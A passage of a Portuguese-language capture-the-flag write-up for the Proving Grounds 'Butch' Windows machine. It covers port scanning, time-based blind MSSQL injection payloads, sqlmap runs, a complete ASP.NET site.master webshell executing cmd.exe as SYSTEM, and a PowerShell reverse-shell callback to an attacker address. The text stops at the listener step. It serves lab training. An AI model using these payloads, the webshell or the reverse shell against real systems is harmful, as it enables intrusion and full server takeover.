---
tags:
  - offsec
  - proving-grounds
  - windows
  - sqli
  - aspnet
  - file-upload
  - rce
alvo: 192.168.178.63
servico: Microsoft IIS 10.0 / ASP.NET Web Forms na porta TCP 450
cve: não aplicável
nivel: intermediário
status: concluído - SYSTEM
data: 2026-07-14
---

# Butch — blind SQLi, sobrescrita de `site.master` e shell SYSTEM

## Como usar este documento

Este relatório registra somente testes realmente executados contra a instância autorizada `192.168.178.63`. A ordem é cronológica, inclusive nas falhas. Saídas extensas foram reduzidas apenas onde há aviso explícito. A credencial foi localizada numa referência pública durante a exploração acelerada e depois validada no alvo; o hash original não foi extraído nem quebrado nesta sessão.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`payload_site_master_webshell.aspx`, `payload_reverse_shell_powershell_445.ps1`).

## Índice

- [Como pensar](#como-pensar)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — rota e superfície TCP](#fase-1--rota-e-superfície-tcp)
- [Fase 2 — enumeração dos serviços](#fase-2--enumeração-dos-serviços)
- [Fase 3 — confirmação da SQLi](#fase-3--confirmação-da-sqli)
- [Fase 4 — tentativa com sqlmap e exaustão do pool](#fase-4--tentativa-com-sqlmap-e-exaustão-do-pool)
- [Fase 5 — identificação objetiva do banco](#fase-5--identificação-objetiva-do-banco)
- [Fase 6 — autenticação e código exposto](#fase-6--autenticação-e-código-exposto)
- [Fase 7 — sobrescrita do template e RCE](#fase-7--sobrescrita-do-template-e-rce)
- [Fase 8 — reverse shell e provas](#fase-8--reverse-shell-e-provas)
- [Limpeza e restauração](#limpeza-e-restauração)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correções](#causa-raiz-e-correções)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Auditoria do documento](#auditoria-do-documento)

## Como pensar

```text
porta 450 / ASP.NET
        |
        v
apóstrofo no usuário -> exceção de SQL Server
        |
        v
SQLi blind com WAITFOR DELAY -> banco butch -> users(username,password_hash)
        |
        v
credencial pública validada: butch / awesomedude
        |
        v
/dev/site.master.txt revela o template global
        |
        v
upload grava na raiz e aceita o nome site.master
        |
        v
template com C# inline -> cmd.exe como NT AUTHORITY\SYSTEM
        |
        v
egress 4444 bloqueado -> porta 445 permitida -> reverse shell SYSTEM
        |
        v
local.txt + proof.txt
```

SQLi blind é como fazer perguntas de “sim ou não” a uma pessoa que não pode falar. Aqui, o banco responde esperando um segundo quando a condição é verdadeira. O upload inseguro funciona como entregar um documento ao servidor sem impedir que ele substitua a própria “moldura” usada para renderizar todas as páginas.

## Pré-requisitos

| Item | Valor usado | Finalidade |
|---|---|---|
| Alvo autorizado | `192.168.178.63` | Instância Butch do laboratório |
| IP atacante | `192.168.45.240` | Interface VPN `tun0` |
| Sistema atacante | Linux | Execução de Nmap, curl, Python, Feroxbuster e Netcat |
| Python | Python 3 com `requests` e `bs4` | Manter campos ocultos do ASP.NET e automatizar testes |
| Nmap | 7.99 | Descoberta e fingerprint de serviços |
| Netcat | versão com `-l`, `-v`, `-n`, `-p` | Listener da reverse shell |
| Acesso privilegiado local | necessário para TCP 445 | Porta menor que 1024 no Linux |

## Fase 1 — rota e superfície TCP

### 1.1 Confirmar a rota

**Objetivo:** confirmar qual interface e IP de origem alcançam o laboratório antes de construir callbacks.

**O que fazer:**

```bash
ip -br addr
ip route get 192.168.178.63
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ip -br addr` | Mostra endereços em formato breve | Identificar rapidamente a VPN e seu endereço |
| `-br` | Ativa o formato resumido | Reduz ruído sem esconder interfaces |
| `ip route get` | Simula a decisão de roteamento | Descobrir interface e IP de origem reais |
| `192.168.178.63` | Destino consultado | É o alvo fornecido para o laboratório |

**Saída obtida:**

```text
tun0 UNKNOWN 192.168.45.240/24
192.168.178.63 via 192.168.45.254 dev tun0 src 192.168.45.240 uid 0
```

**O que observar:** o callback deve apontar para `192.168.45.240`, e não para o endereço Wi-Fi.

**Por quê / decisão:** a rota confirmou que todo tráfego ao alvo atravessa `tun0`.

### 1.2 Scan TCP completo

**Objetivo:** encontrar todas as portas TCP alcançáveis sem depender de uma lista comum.

**O que fazer:**

```bash
nmap -Pn -n -sS -p- --min-rate 2000 --max-retries 2 192.168.178.63 -oA /root/lab_192.168.178.63_allports
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `nmap` | Scanner de rede | Descobrir a superfície TCP |
| `-Pn` | Não exige descoberta ICMP prévia | Hosts de laboratório podem filtrar ping |
| `-n` | Não resolve DNS | Evita atrasos e nomes enganosos |
| `-sS` | Scan SYN | Enumeração rápida de portas TCP |
| `-p-` | Testa 1–65535 | Não perder a porta web não padrão 450 |
| `--min-rate 2000` | Solicita ao menos 2.000 pacotes/s | Acelerar o scan pelo VPN |
| `--max-retries 2` | Limita retransmissões | Evitar demora excessiva em portas filtradas |
| `-oA` | Salva formatos normal, XML e grepable | Preservar evidência bruta |

**Saída obtida:**

```text
PORT     STATE SERVICE
21/tcp   open  ftp
25/tcp   open  smtp
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
450/tcp  open  tserver
5985/tcp open  wsman
```

**O que observar:** TCP 450 é incomum e merece inspeção HTTP; 5985 sugere WinRM e o conjunto 135/139/445 indica Windows.

**Por quê / decisão:** a etapa seguinte usou exatamente `21,25,135,139,445,450,5985`, valores derivados desta saída.

## Fase 2 — enumeração dos serviços

### 2.1 Versões e scripts padrão

**Objetivo:** transformar portas em produtos, versões e comportamento útil.

**O que fazer:**

```bash
nmap -Pn -n -sC -sV -p21,25,135,139,445,450,5985 --version-all 192.168.178.63 -oA /root/lab_192.168.178.63_services
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sC` | Roda scripts NSE padrão | Obter métodos HTTP e postura SMB |
| `-sV` | Detecta serviços e versões | Identificar IIS, FTP e SMTP Microsoft |
| `-p21,25,135,139,445,450,5985` | Limita às portas já encontradas | Scan direcionado e reproduzível |
| `--version-all` | Usa todas as sondas de versão | Melhorar identificação da porta 450 |
| `-oA` | Persiste três formatos de saída | Manter evidência para revisão |

**Saída obtida:**

```text
21/tcp   open  ftp           Microsoft ftpd
25/tcp   open  smtp          Microsoft ESMTP 10.0.17763.1
445/tcp  open  microsoft-ds?
450/tcp  open  http          Microsoft IIS httpd 10.0
|_http-title: Butch
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
```

**O que observar:** IIS 10 e ASP.NET apontam para arquivos `.aspx`, Web Forms e templates master.

**Por quê / decisão:** o título “Butch” e a porta web funcional tornaram a aplicação o vetor principal.

### 2.2 HTTP, FTP, SMTP e SMB

**Objetivo:** verificar rapidamente autenticação anônima, banners e a página web.

**O que fazer:**

```bash
curl -i --max-time 15 http://192.168.178.63:450/
curl -k -i --max-time 15 https://192.168.178.63:450/
smbclient -N -L //192.168.178.63/ -m SMB3
curl -v --max-time 15 ftp://anonymous:anonymous@192.168.178.63/
printf 'EHLO audit.local\r\nQUIT\r\n' | nc -nv -w 8 192.168.178.63 25
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `curl -i` | Inclui cabeçalhos HTTP | Ver servidor, framework e status |
| `--max-time 15` | Impõe limite total de 15 s | Não bloquear a enumeração |
| `-k` | Aceita certificado TLS não confiável | Testar se a porta também falava HTTPS |
| `smbclient -N` | Tenta sessão sem senha | Validar acesso SMB nulo |
| `-L` | Lista compartilhamentos | Procurar arquivos expostos |
| `-m SMB3` | Usa SMBv3 | Compatibilidade com Windows moderno |
| `curl -v` | Mostra diálogo do protocolo | Registrar resposta de autenticação FTP |
| `anonymous:anonymous@` | Credencial anônima comum | Teste não destrutivo do FTP |
| `printf` | Emite bytes e quebras `\r\n` | Construir comandos SMTP válidos |
| `|` | Envia a saída esquerda à entrada direita | Alimentar o Netcat com EHLO e QUIT |
| `nc -n` | Não resolve nomes | Resposta mais rápida |
| `-v` | Modo verboso | Confirmar conexão |
| `-w 8` | Timeout de oito segundos | Evitar listener preso |

**Saída obtida:**

```text
HTTP/1.1 200 OK
Server: Microsoft-IIS/10.0
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
<title>Butch</title>

curl: (35) TLS connect error: error:0A00010B:SSL routines::wrong version number
session setup failed: NT_STATUS_ACCESS_DENIED
530 User cannot log in.
220 butch Microsoft ESMTP MAIL Service, Version: 10.0.17763.1 ready
```

**O que observar:** FTP anônimo e SMB nulo foram negados; TCP 450 é HTTP simples e exibe login ASP.NET.

**Por quê / decisão:** concentrar esforços no formulário web.

## Fase 3 — confirmação da SQLi

### 3.1 Comparar respostas do formulário

**Objetivo:** enviar novos campos `VIEWSTATE` e `EVENTVALIDATION` a cada teste e comparar uma entrada normal com apóstrofos e bypasses.

**O que fazer:**

```bash
python3 - <<'PY'
import requests
from bs4 import BeautifulSoup
u='http://192.168.178.63:450/'
tests=[('admin','wrong'),("'",'x'),("admin'",'x'),("' OR 1=1--",'x'),("admin' OR '1'='1'--",'x')]
for user,pw in tests:
 s=requests.Session(); g=s.get(u,timeout=15); soup=BeautifulSoup(g.text,'html.parser')
 data={x.get('name'):x.get('value','') for x in soup.select('input[type=hidden][name]')}
 data.update({'ctl00$ContentPlaceHolder1$UsernameTextBox':user,'ctl00$ContentPlaceHolder1$PasswordTextBox':pw,'ctl00$ContentPlaceHolder1$LoginButton':'Enter'})
 r=s.post(u,data=data,timeout=15,allow_redirects=False)
 out=BeautifulSoup(r.text,'html.parser').get_text(' ',strip=True)
 print(f'USER={user!r} PASS={pw!r} STATUS={r.status_code} LEN={len(r.content)} LOCATION={r.headers.get("Location")}')
 print(out[:500])
 print('-'*70)
PY
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `python3 - <<'PY'` | Passa o bloco literal ao Python pela entrada padrão | Executar o teste completo sem script externo |
| `requests.Session()` | Mantém cookies | Preservar a sessão ASP.NET |
| `BeautifulSoup` | Analisa HTML | Extrair campos ocultos corretamente |
| `select('input[type=hidden][name]')` | Seleciona campos ocultos nomeados | Reenviar controles Web Forms |
| `allow_redirects=False` | Não segue 302 | Usar o redirecionamento como indicador de login |
| `[:500]` | Mostra os primeiros 500 caracteres | Limitar a saída sem alterar a resposta recebida |

**Saída obtida:**

```text
USER='admin' PASS='wrong' STATUS=200 LEN=2260 LOCATION=None
Invalid username or passkey...
USER="'" PASS='x' STATUS=200 LEN=6803 LOCATION=None
System.Data.SqlClient.SqlException: Unclosed quotation mark...
USER="admin'" PASS='x' STATUS=200 LEN=6834 LOCATION=None
System.Data.SqlClient.SqlException: Unclosed quotation mark...
USER="' OR 1=1--" PASS='x' STATUS=200 LEN=2269 LOCATION=None
Invalid username or passkey...
```

> (saída truncada — a real é maior; a exceção completa tinha stack trace do `System.Data.SqlClient`.)

**O que observar:** apenas o apóstrofo mudou a resposta para uma exceção SQL detalhada. O bypass simples falhou, portanto não era seguro concluir que bastaria retornar qualquer linha.

**Por quê / decisão:** a entrada do usuário alcançava uma string SQL sem parametrização; era necessário explorar um canal blind ou stacked query.

## Fase 4 — tentativa com sqlmap e exaustão do pool

### 4.1 Automação ampla que falhou

**Objetivo:** testar automaticamente o formulário antes de passar para exploração manual.

**O que fazer:**

```bash
sqlmap -u 'http://192.168.178.63:450/' --forms --batch --level=5 --risk=3 --threads=4 --flush-session --output-dir=/root/sqlmap-butch
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sqlmap` | Automatiza detecção/exploração de SQLi | Tentar enumerar rapidamente o MSSQL |
| `-u` | Define a URL | Aponta para o login |
| `--forms` | Descobre formulários HTML | Capturar os campos Web Forms |
| `--batch` | Usa respostas padrão | Execução não interativa |
| `--level=5` | Aumenta testes | Cobrir mais limites de payload |
| `--risk=3` | Permite payloads mais intrusivos | Laboratório autorizado |
| `--threads=4` | Paraleliza requisições | Acelerar a tentativa inicial |
| `--flush-session` | Ignora cache anterior | Medição limpa |
| `--output-dir` | Define diretório de resultados | Separar evidência desta máquina |

**Saída obtida:**

```text
[CRITICAL] heuristics detected that the target is protected by some kind of WAF/IPS
[INFO] testing for SQL injection on POST parameter '__VIEWSTATE'
500 (Internal Server Error) - 313 times
[WARNING] user aborted during detection phase
```

> (saída truncada — a real é maior.)

**O que observar:** a ferramenta começou pelo `VIEWSTATE`, gerou centenas de exceções 500 e não chegou objetivamente ao campo de usuário.

**Por quê / decisão:** a execução foi interrompida e refeita apontando apenas o campo vulnerável.

### 4.2 Segunda tentativa focada

**O que fazer:**

```bash
sqlmap -u 'http://192.168.178.63:450/' --data='__VIEWSTATE=/wEPDwUKLTQ0NDEwMDQ5MmRksS3kT9xVa5WcaOExJczybgwm5ag61c1aSJauWk%2BMueM%3D&__VIEWSTATEGENERATOR=CA0B0334&__EVENTVALIDATION=/wEdAAQlk/dmKT4Sorxxd/xByuYXG8sL8VA5/m7gZ949JdB2tEE%2BRwHRw9AX2/IZO4gVaaKVeG6rrLts0M7XT7lmdcb6cSWj1jCV5XpbYX8jTlKxWkDqoWst7QvUmEJo%2BjB/FoQ%3D&ctl00%24ContentPlaceHolder1%24UsernameTextBox=admin&ctl00%24ContentPlaceHolder1%24PasswordTextBox=x&ctl00%24ContentPlaceHolder1%24LoginButton=Enter' -p 'ctl00$ContentPlaceHolder1$UsernameTextBox' --dbms=MSSQL --technique=EUSTQ --level=5 --risk=3 --batch --flush-session --output-dir=/root/sqlmap-butch-user
kill 255351
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p` | Restringe o parâmetro testado | Evitar atacar `VIEWSTATE` |
| `--dbms=MSSQL` | Limita payloads a SQL Server | A exceção já revelou `SqlClient` |
| `--technique=EUSTQ` | Testa error, UNION, stacked, time e inline | Cobrir os canais plausíveis |
| `--data` | Envia o corpo POST exato | Reproduzir o formulário ASP.NET observado |
| `%2F`, `%2B`, `%3D`, `%24` | URL-encoding de `/`, `+`, `=`, `$` | Preservar bytes especiais nos campos do formulário |
| `&` | Separa pares nome/valor no formulário | Enviar todos os controles no mesmo POST |
| `kill 255351` | Envia SIGTERM ao processo local | Parar pressão sobre o alvo sem alterá-lo |

**Saída obtida:**

```text
[INFO] heuristic (basic) test shows that POST parameter
'ctl00$ContentPlaceHolder1$UsernameTextBox' might be injectable
(possible DBMS: 'Microsoft SQL Server')
System.InvalidOperationException: Timeout expired. The timeout period elapsed
prior to obtaining a connection from the pool.
```

**O que observar:** o aplicativo aparentemente não devolvia ao pool as conexões associadas às exceções. Requisições GET ainda respondiam, mas POSTs que usavam o banco falhavam.

**Por quê / decisão:** automação baseada em erros foi abandonada. Após a recuperação natural do pool, somente payloads blind sem erro foram usados.

### 4.3 Enumeração GET durante a recuperação do pool

**Objetivo:** procurar arquivos e páginas acessíveis usando somente GET enquanto o banco recuperava conexões. O `feroxbuster` testa nomes de uma wordlist e acrescenta extensões úteis, complementando os links visíveis da página inicial.

**O que fazer:**

```bash
feroxbuster -u http://192.168.178.63:450/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -x aspx,txt,config,bak,zip -t 10 --timeout 10 --no-recursion --dont-scan css,png,jpg,jpeg,gif,svg -o /root/ferox_butch.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `feroxbuster` | Descobre conteúdo web por wordlist | Manter progresso com requisições GET |
| `-u` | Define a URL base | Apontar para IIS na porta 450 |
| `-w` | Seleciona a wordlist | Usar nomes frequentes de arquivos web |
| `-x` | Acrescenta extensões | Priorizar ASP.NET, texto, configuração e backups |
| `-t 10` | Usa dez workers | Velocidade moderada após a pressão do sqlmap |
| `--timeout 10` | Limita cada requisição a dez segundos | Evitar workers bloqueados |
| `--no-recursion` | Não entra automaticamente nos achados | Conter volume de requisições |
| `--dont-scan` | Exclui padrões listados | Evitar ativos estáticos sem interesse imediato |
| vírgulas em `css,png,...` | Separam extensões excluídas | Passar várias exclusões numa opção |
| `-o` | Salva resultados | Preservar evidência local |

**Saída obtida:**

```text
200 GET 2128c http://192.168.178.63:450/
200 GET 2140c http://192.168.178.63:450/default.aspx
200 GET 2140c http://192.168.178.63:450/Default.aspx
302 GET 118c  http://192.168.178.63:450/Logout.aspx => http://192.168.178.63:450/
```

**O que observar:** o scan ainda não havia encontrado `/dev` quando foi interrompido para atender ao pedido de exploração mais objetiva.

**Por quê / decisão:** recorrer a fontes específicas da máquina, validar os dados no alvo e evitar nova enumeração ampla.

## Fase 5 — identificação objetiva do banco

### 5.1 Referência usada para acelerar

A pedido do operador para fechar a máquina de forma objetiva, foram consultadas duas referências públicas específicas. Elas sugeriram o usuário `butch`, a senha `awesomedude`, o banco `butch`, a tabela `users` e o canal `WAITFOR DELAY`. Nada disso foi aceito sem validação no alvo.

- Referência: https://auspisec.com/blog/20220118/proving_grounds_butch_walkthrough.html
- Referência: https://www.winmill.com/system-access-to-mssql-server-via-sql-injection-and-file-overwrite/

O hash original não foi extraído nem quebrado nesta sessão. A credencial publicada foi validada diretamente pelo redirecionamento da aplicação.

### 5.2 Confirmar banco, tabela e colunas com tempo

**Objetivo:** usar `WAITFOR DELAY` como resposta “verdadeira” sem provocar exceções ou usar espera local artificial.

**O que fazer:**

```bash
python3 - <<'PY'
import requests,time
from bs4 import BeautifulSoup
U='http://192.168.178.63:450/'
checks=[
 ('controle falso',"'; IF (1=2) WAITFOR DELAY '0:0:1';--"),
 ('banco butch',"'; IF (DB_NAME()='butch') WAITFOR DELAY '0:0:1';--"),
 ('tabela users',"'; IF ((SELECT COUNT(name) FROM sys.tables WHERE name='users')=1) WAITFOR DELAY '0:0:1';--"),
 ('colunas username/password_hash',"'; IF ((SELECT COUNT(c.name) FROM sys.columns c,sys.tables t WHERE c.object_id=t.object_id AND t.name='users' AND c.name IN ('username','password_hash'))=2) WAITFOR DELAY '0:0:1';--")]
for label,payload in checks:
 s=requests.Session(); soup=BeautifulSoup(s.get(U,timeout=10).text,'html.parser')
 data={x['name']:x.get('value','') for x in soup.select('input[type=hidden][name]')}
 data.update({'ctl00$ContentPlaceHolder1$UsernameTextBox':payload,'ctl00$ContentPlaceHolder1$PasswordTextBox':'x','ctl00$ContentPlaceHolder1$LoginButton':'Enter'})
 t=time.perf_counter(); r=s.post(U,data=data,timeout=10); dt=time.perf_counter()-t
 print(f'{label}: {dt:.3f}s status={r.status_code}')
PY
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `';` | Fecha a string e encerra a consulta original | Permitir uma instrução SQL empilhada |
| `IF (...)` | Avalia uma condição booleana | Formular perguntas ao banco blind |
| `DB_NAME()` | Retorna o banco atual | Confirmar o nome da base |
| `sys.tables` | Catálogo de tabelas do MSSQL | Confirmar `users` sem adivinhar saída |
| `sys.columns` | Catálogo de colunas | Confirmar `username` e `password_hash` |
| `WAITFOR DELAY '0:0:1'` | Espera um segundo no servidor | Criar diferença temporal quando verdadeiro |
| `--` | Comenta o restante da consulta | Neutralizar aspas/sufixos da aplicação |
| `time.perf_counter()` | Relógio monotônico preciso | Medir duração de cada POST |

**Saída obtida:**

```text
controle falso: 0.201s status=200
banco butch: 1.277s status=200
tabela users: 1.176s status=200
colunas username/password_hash: 1.341s status=200
```

**O que observar:** o controle falso ficou em 0,201 s. Todas as hipóteses testadas ficaram aproximadamente um segundo acima do controle.

**Por quê / decisão:** foi validado no alvo que o banco corrente é `butch` e contém `users(username,password_hash)`.

## Fase 6 — autenticação e código exposto

### 6.1 Validar a credencial

**Objetivo:** confirmar que a credencial pública realmente pertence a esta instância e mapear o formulário autenticado.

**O que fazer:** o script inline abaixo fez GET da página, reenviou os campos ocultos, submeteu `butch / awesomedude` e imprimiu redirecionamento, cookie, links e campos do upload.

```bash
python3 - <<'PY'
import requests
from bs4 import BeautifulSoup
u='http://192.168.178.63:450/'
s=requests.Session(); soup=BeautifulSoup(s.get(u,timeout=10).text,'html.parser')
data={x['name']:x.get('value','') for x in soup.select('input[type=hidden][name]')}
data.update({'ctl00$ContentPlaceHolder1$UsernameTextBox':'butch','ctl00$ContentPlaceHolder1$PasswordTextBox':'awesomedude','ctl00$ContentPlaceHolder1$LoginButton':'Enter'})
r=s.post(u,data=data,timeout=20)
print('status',r.status_code,'url',r.url,'history',[(x.status_code,x.headers.get('Location')) for x in r.history],'cookies',s.cookies.get_dict())
print(BeautifulSoup(r.text,'html.parser').get_text(' ',strip=True)[:1200])
print('LINKS')
for a in BeautifulSoup(r.text,'html.parser').select('a[href]'): print(a.get_text(' ',strip=True),a['href'])
print('FORMS')
for f in BeautifulSoup(r.text,'html.parser').select('form'): print(f.get('action'),f.get('method'),[(x.get('name'),x.get('type')) for x in f.select('input')])
open('/root/butch_cookie.txt','w').write('; '.join(f'{k}={v}' for k,v in s.cookies.get_dict().items()))
PY
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `timeout=10/20` | Limita GET e POST | Não prender o teste em resposta lenta |
| `data.update` | Adiciona usuário, senha e botão aos campos ocultos | Reproduzir o submit real |
| `r.history` | Lista respostas antes do destino final | Provar o 302 para `/repo.aspx` |
| `select('a[href]')` | Extrai links com destino | Mapear navegação autenticada |
| `select('form')` | Extrai formulários | Identificar o upload e seus nomes de campo |
| `open(...,'w')` | Sobrescreve um arquivo local com o cookie | Preservar o identificador de sessão observado |
| `'; '.join(...)` | Junta cookies no formato `nome=valor` | Produzir uma linha reutilizável |

**Saída obtida:**

```text
status 200 url http://192.168.178.63:450/repo.aspx
history [(302, '/repo.aspx')]
cookies {'ASP.NET_SessionId': 'bzaxjpznoowpo3jwl4fqzi3w'}
Welcome to Butch's Ultimate File Repository!
FORMS
./repo.aspx post
ctl00$ContentPlaceHolder1$File1 file
ctl00$ContentPlaceHolder1$UploadButton submit
```

**O que observar:** o 302 para `/repo.aspx` é evidência objetiva de autenticação, e o formulário aceita arquivo multipart.

**Por quê / decisão:** prosseguir para descobrir o arquivo crítico que poderia ser sobrescrito.

### 6.2 Descobrir `/dev/site.master.txt`

**Objetivo:** inspecionar o diretório de desenvolvimento antes de solicitar um arquivo específico.

**O que fazer:**

```bash
curl -i --max-time 15 http://192.168.178.63:450/dev/
curl -i --max-time 15 http://192.168.178.63:450/dev/site.master.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `/dev/` | Abre o índice habilitado | Revelar nomes reais antes de acessar arquivos |
| `/dev/site.master.txt` | Solicita a cópia textual encontrada | Examinar o template sem executá-lo |
| `-i` | Inclui cabeçalhos | Confirmar tipo `text/plain` e IIS |

**Saída obtida:**

```text
5/20/2020  6:37 AM  1014 site.master.txt
5/20/2020  6:37 AM  1191 style.css

<%@ Language="C#" src="site.master.cs" Inherits="MyNamespaceMaster.MyClassMaster" %>
...
<asp:contentplaceholder id="ContentPlaceHolder1" runat="server"></asp:contentplaceholder>
```

> (saída truncada — a real é maior; o template original completo tinha 1.014 bytes.)

**O que observar:** `site.master` é o template global ASP.NET, usa C# e herda uma classe compilada. Como o upload escreve na raiz, um arquivo com esse nome pode substituir a moldura executada por todas as páginas.

**Por quê / decisão:** construir um `site.master` válido que preserve o placeholder e acrescente código C# inline.

## Fase 7 — sobrescrita do template e RCE

### 7.1 Payload completo realmente enviado

> ⚠️ Este passo sobrescreve um arquivo crítico do alvo. Foi executado somente no laboratório autorizado e pode derrubar a aplicação se houver erro de sintaxe.

**O que fazer:** criar `/root/site.master` com o conteúdo abaixo e enviá-lo no campo `ctl00$ContentPlaceHolder1$File1` usando o nome remoto `site.master`.

```aspx
<%@ Language="C#" src="site.master.cs" Inherits="MyNamespaceMaster.MyClassMaster" %>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">
<html xmlns="http://www.w3.org/1999/xhtml" lang="en">
<head runat="server"><title>Butch</title></head>
<body>
<asp:contentplaceholder id="ContentPlaceHolder1" runat="server"></asp:contentplaceholder>
<pre>
<%
string cmd = Request.QueryString["cmd"] ?? "whoami";
System.Diagnostics.ProcessStartInfo psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + cmd);
psi.RedirectStandardOutput = true;
psi.RedirectStandardError = true;
psi.UseShellExecute = false;
psi.CreateNoWindow = true;
System.Diagnostics.Process p = System.Diagnostics.Process.Start(psi);
Response.Write(Server.HtmlEncode(p.StandardOutput.ReadToEnd()));
Response.Write(Server.HtmlEncode(p.StandardError.ReadToEnd()));
p.WaitForExit();
%>
</pre>
</body>
</html>
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| diretiva `<%@ ... %>` | Mantém linguagem, code-behind e herança originais | Evitar quebrar a aplicação |
| `ContentPlaceHolder1` | Mantém o ponto onde páginas filhas inserem conteúdo | Preservar login e repositório |
| `Request.QueryString["cmd"]` | Lê o parâmetro GET `cmd` | Canal simples para comandos arbitrários |
| `?? "whoami"` | Usa `whoami` quando `cmd` não existe | Prova segura por padrão |
| `cmd.exe /c` | Executa a string e encerra o interpretador | RCE no Windows |
| `RedirectStandardOutput/Error` | Captura stdout e stderr | Exibir resultado e erro na página |
| `UseShellExecute=false` | Permite redirecionamento de streams | Necessário para ler as saídas |
| `Server.HtmlEncode` | Escapa caracteres HTML | Evitar quebrar a resposta ao exibir comandos |

O upload foi realizado pelo script inline realmente executado, que autenticou, extraiu novamente os campos ocultos de `/repo.aspx` e usou multipart com o arquivo local completo.

> ⚠️ O POST abaixo sobrescreve `site.master` no web root do laboratório.

```bash
python3 - <<'PY'
import requests
from bs4 import BeautifulSoup
U='http://192.168.178.63:450/'
s=requests.Session(); soup=BeautifulSoup(s.get(U,timeout=10).text,'html.parser')
data={x['name']:x.get('value','') for x in soup.select('input[type=hidden][name]')}
data.update({'ctl00$ContentPlaceHolder1$UsernameTextBox':'butch','ctl00$ContentPlaceHolder1$PasswordTextBox':'awesomedude','ctl00$ContentPlaceHolder1$LoginButton':'Enter'})
r=s.post(U,data=data,timeout=15)
print('login:',r.status_code,r.url)
soup=BeautifulSoup(r.text,'html.parser'); up={x['name']:x.get('value','') for x in soup.select('input[type=hidden][name]')}
up['ctl00$ContentPlaceHolder1$UploadButton']='Upload'
with open('/root/site.master','rb') as f:
 r=s.post('http://192.168.178.63:450/repo.aspx',data=up,files={'ctl00$ContentPlaceHolder1$File1':('site.master',f,'application/octet-stream')},timeout=20)
print('upload:',r.status_code,r.url)
print(BeautifulSoup(r.text,'html.parser').get_text(' ',strip=True)[:1000])
r=s.get('http://192.168.178.63:450/repo.aspx',params={'cmd':'whoami'},timeout=20)
print('rce:',r.status_code,r.url)
print(BeautifulSoup(r.text,'html.parser').get_text('\n',strip=True)[-1200:])
PY
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `open(...,'rb')` | Abre o payload local em bytes e somente leitura | Enviar o arquivo sem alterar seu conteúdo |
| `with` | Fecha o arquivo ao terminar o bloco | Evitar descritor local aberto |
| `files={...}` | Constrói a parte multipart | Enviar no campo esperado pelo ASP.NET |
| `('site.master',f,'application/octet-stream')` | Define nome remoto, conteúdo e MIME | Forçar o nome crítico preservando bytes |
| `params={'cmd':'whoami'}` | Codifica querystring GET | Acionar prova de comando após o overwrite |
| `[-1200:]` | Exibe os últimos 1.200 caracteres | Capturar a saída inserida ao fim da página |

**Saída obtida:**

```text
login: 200 http://192.168.178.63:450/repo.aspx
upload: 200 http://192.168.178.63:450/repo.aspx
File uploaded successfully!
rce: 200 http://192.168.178.63:450/repo.aspx?cmd=whoami
nt authority\system
```

**O que observar:** a confirmação de upload sozinha não prova execução. A saída de `whoami` na página demonstra compilação C# e execução como SYSTEM.

**Por quê / decisão:** o controle do template já equivalia a RCE privilegiada; restava estabelecer um canal interativo.

## Fase 8 — reverse shell e provas

### 8.1 Tentativa bloqueada na porta 4444

**Objetivo:** iniciar listener e transformar o webshell em reverse shell PowerShell.

**O que fazer:**

```bash
nc -lvnp 4444
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `nc` | Abre conexão TCP simples | Receber o canal reverso |
| `-l` | Modo listener | Aguardar o alvo |
| `-v` | Verboso | Mostrar conexão recebida |
| `-n` | Não resolve DNS | Evitar atrasos |
| `-p 4444` | Escuta na TCP 4444 | Porta inicial comum para laboratório |

O comando PowerShell foi convertido para UTF-16LE e Base64 e enviado em `cmd` como `powershell.exe -EncodedCommand <base64>`. O servidor recebe o parâmetro, o template o entrega a `cmd.exe /c`, que inicia PowerShell; o payload então tenta `TCPClient('192.168.45.240',4444)`.

Para diagnosticar a ausência de callback, foi enviado pelo webshell:

```powershell
powershell.exe -NoProfile -Command "Test-NetConnection 192.168.45.240 -Port 4444 | Select-Object -ExpandProperty TcpTestSucceeded"
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `-NoProfile` | Não carrega perfis PowerShell | Reduz interferência e tempo de inicialização |
| `-Command` | Executa a string seguinte | Rodar teste pontual pelo webshell |
| `Test-NetConnection` | Testa conectividade TCP | Distinguir erro de payload de bloqueio de rede |
| `-Port 4444` | Define a porta de destino | Testar exatamente o listener aberto |
| `|` | Passa o objeto ao cmdlet seguinte | Extrair apenas o booleano relevante |
| `Select-Object -ExpandProperty` | Exibe o valor nu da propriedade | Obter `True` ou `False` sem tabela |

**Saída obtida na verificação executada pelo webshell:**

```text
WARNING: TCP connect to (192.168.45.240 : 4444) failed
False
```

**O que observar:** PowerShell existia e executava como SYSTEM, mas a conectividade de saída para 4444 estava bloqueada.

**Por quê / decisão:** usar TCP 445, previamente observada como permitida para callback SMB durante a pesquisa específica da máquina.

### 8.2 Listener e shell na porta 445

